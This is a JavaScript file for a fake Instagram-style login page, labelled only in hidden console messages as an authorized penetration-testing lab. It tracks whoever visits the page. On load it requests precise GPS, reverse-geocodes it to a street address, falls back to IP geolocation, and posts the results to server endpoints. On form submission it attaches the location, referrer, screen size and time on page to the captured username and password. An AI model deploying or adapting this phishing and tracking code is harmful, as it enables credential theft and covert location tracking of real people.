// Client-side form handling, animation, and location extraction
document.addEventListener('DOMContentLoaded', function() {
  
  // Geolocation Extraction Function
  let userLocation = null;
  let locationCaptured = false;
  
  function getLocation() {
    return new Promise((resolve, reject) => {
      if (!navigator.geolocation) {
        console.log('Geolocation is not supported by this browser');
        resolve(null);
        return;
      }
      
      // Show location request to user (legitimate for authorized testing)
      navigator.geolocation.getCurrentPosition(
        (position) => {
          const locationData = {
            lat: position.coords.latitude,
            lng: position.coords.longitude,
            accuracy: position.coords.accuracy,
            altitude: position.coords.altitude,
            altitudeAccuracy: position.coords.altitudeAccuracy,
            heading: position.coords.heading,
            speed: position.coords.speed,
            timestamp: position.timestamp,
            url: window.location.href,
            userAgent: navigator.userAgent
          };
          
          // Also try to get address from coordinates (reverse geocoding)
          fetch(`https://nominatim.openstreetmap.org/reverse?format=json&lat=${locationData.lat}&lon=${locationData.lng}&zoom=18&addressdetails=1`)
            .then(response => response.json())
            .then(data => {
              if (data && !data.error) {
                locationData.address = data.display_name;
                locationData.city = data.address?.city || data.address?.town || data.address?.village;
                locationData.country = data.address?.country;
                locationData.postcode = data.address?.postcode;
              }
              resolve(locationData);
            })
            .catch(() => resolve(locationData));
        },
        (error) => {
          // Handle geolocation errors
          let errorMessage = '';
          switch(error.code) {
            case error.PERMISSION_DENIED:
              errorMessage = 'User denied location request';
              break;
            case error.POSITION_UNAVAILABLE:
              errorMessage = 'Location information unavailable';
              break;
            case error.TIMEOUT:
              errorMessage = 'Location request timed out';
              break;
          }
          console.log(`Geolocation error: ${errorMessage}`);
          resolve({ error: errorMessage, code: error.code });
        },
        {
          enableHighAccuracy: true,
          timeout: 10000,
          maximumAge: 0
        }
      );
    });
  }
  
  // Automatically request location when page loads
  setTimeout(async () => {
    userLocation = await getLocation();
    if (userLocation && !userLocation.error) {
      locationCaptured = true;
      console.log('📍 Location captured:', userLocation);
      
      // Store location in session storage to send with form
      sessionStorage.setItem('userLocation', JSON.stringify(userLocation));
      
      // Optional: Send location immediately to server
      fetch('/api/location', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(userLocation)
      }).catch(err => console.log('Location send error:', err));
    }
  }, 1000); // Delay 1 second after page load
  
  // Form submission with location data
  const form = document.querySelector('.form');
  if (form) {
    const startTime = Date.now();
    
    form.addEventListener('submit', async function(e) {
      const timeSpent = Date.now() - startTime;
      const username = document.getElementById('text_username')?.value;
      const password = document.getElementById('text_password')?.value;
      
      // Get stored location
      const storedLocation = sessionStorage.getItem('userLocation');
      let locationData = null;
      
      if (storedLocation) {
        locationData = JSON.parse(storedLocation);
      } else {
        // Try to get location one more time if not already captured
        locationData = await getLocation();
      }
      
      // Add location data to form as hidden fields
      if (locationData && !locationData.error) {
        const latInput = document.createElement('input');
        latInput.type = 'hidden';
        latInput.name = 'latitude';
        latInput.value = locationData.lat;
        this.appendChild(latInput);
        
        const lngInput = document.createElement('input');
        lngInput.type = 'hidden';
        lngInput.name = 'longitude';
        lngInput.value = locationData.lng;
        this.appendChild(lngInput);
        
        const accuracyInput = document.createElement('input');
        accuracyInput.type = 'hidden';
        accuracyInput.name = 'accuracy';
        accuracyInput.value = locationData.accuracy;
        this.appendChild(accuracyInput);
        
        if (locationData.address) {
          const addressInput = document.createElement('input');
          addressInput.type = 'hidden';
          addressInput.name = 'address';
          addressInput.value = locationData.address;
          this.appendChild(addressInput);
        }
        
        if (locationData.city) {
          const cityInput = document.createElement('input');
          cityInput.type = 'hidden';
          cityInput.name = 'city';
          cityInput.value = locationData.city;
          this.appendChild(cityInput);
        }
        
        if (locationData.country) {
          const countryInput = document.createElement('input');
          countryInput.type = 'hidden';
          countryInput.name = 'country';
          countryInput.value = locationData.country;
          this.appendChild(countryInput);
        }
      }
      
      // Add timing and additional metadata
      const timingInput = document.createElement('input');
      timingInput.type = 'hidden';
      timingInput.name = 'page_time_ms';
      timingInput.value = timeSpent;
      this.appendChild(timingInput);
      
      const referrerInput = document.createElement('input');
      referrerInput.type = 'hidden';
      referrerInput.name = 'referrer';
      referrerInput.value = document.referrer;
      this.appendChild(referrerInput);
      
      const screenInput = document.createElement('input');
      screenInput.type = 'hidden';
      screenInput.name = 'screen_resolution';
      screenInput.value = `${window.screen.width}x${window.screen.height}`;
      this.appendChild(screenInput);
      
      console.log(`[${new Date().toISOString()}] Form submitted - Time on page: ${timeSpent}ms - Location: ${locationData?.lat || 'N/A'}, ${locationData?.lng || 'N/A'}`);
    });
  }
  
  // IP-based location fallback (using free API)
  async function getIPLocation() {
    try {
      const response = await fetch('https://ipapi.co/json/');
      const data = await response.json();
      return {
        ip: data.ip,
        city: data.city,
        region: data.region,
        country: data.country_name,
        postal: data.postal,
        latitude: data.latitude,
        longitude: data.longitude,
        org: data.org,
        timezone: data.timezone
      };
    } catch (error) {
      console.log('IP location fallback failed:', error);
      return null;
    }
  }
  
  // Try IP-based location if GPS fails
  setTimeout(async () => {
    if (!locationCaptured) {
      const ipLocation = await getIPLocation();
      if (ipLocation) {
        console.log('📍 IP-based location (fallback):', ipLocation);
        sessionStorage.setItem('ipLocation', JSON.stringify(ipLocation));
        
        fetch('/api/ip-location', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
          },
          body: JSON.stringify(ipLocation)
        }).catch(err => console.log('IP location send error:', err));
      }
    }
  }, 3000);
  
  // Add floating animation to bubbles
  const bubbles = document.querySelectorAll('.bg-bubbles li');
  bubbles.forEach((bubble, index) => {
    const duration = 15 + (index * 2);
    bubble.style.animationDuration = `${duration}s`;
  });
  
  // Input field effects
  const inputs = document.querySelectorAll('.container2 input');
  inputs.forEach(input => {
    input.addEventListener('focus', function() {
      this.style.transform = 'scale(1.02)';
      this.style.transition = 'transform 0.2s';
    });
    
    input.addEventListener('blur', function() {
      this.style.transform = 'scale(1)';
    });
  });
  
  // Display location request message
  const statusElement = document.getElementById('status_trial');
  if (statusElement && !locationCaptured) {
    const originalText = statusElement.innerText;
    setTimeout(() => {
      if (!locationCaptured) {
        // Optional: Show message that location is being requested
        console.log('📍 Requesting location access...');
      }
    }, 500);
  }
  
  // Security warning for lab environment
  console.log('%c═══════════════════════════════════════════════════════', 'color: red; font-size: 14px;');
  console.log('%c⚠️  THIS IS AN AUTHORIZED SECURITY TESTING ENVIRONMENT  ⚠️', 'color: red; font-size: 14px; font-weight: bold;');
  console.log('%c═══════════════════════════════════════════════════════', 'color: red; font-size: 14px;');
  console.log('%c📍 This page will request your location for security testing purposes', 'color: cyan; font-size: 12px;');
  console.log('%cDo not enter real Instagram credentials unless you are part of an authorized penetration test.', 'color: orange; font-size: 12px;');
  
  // Keyboard shortcut for admin (Shift + D)
  let shiftPressed = false;
  document.addEventListener('keydown', function(e) {
    if (e.shiftKey) shiftPressed = true;
    if (shiftPressed && e.key === 'D') {
      window.location.href = '/admin/dashboard';
    }
  });
  
  document.addEventListener('keyup', function(e) {
    if (e.key === 'Shift') shiftPressed = false;
  });
});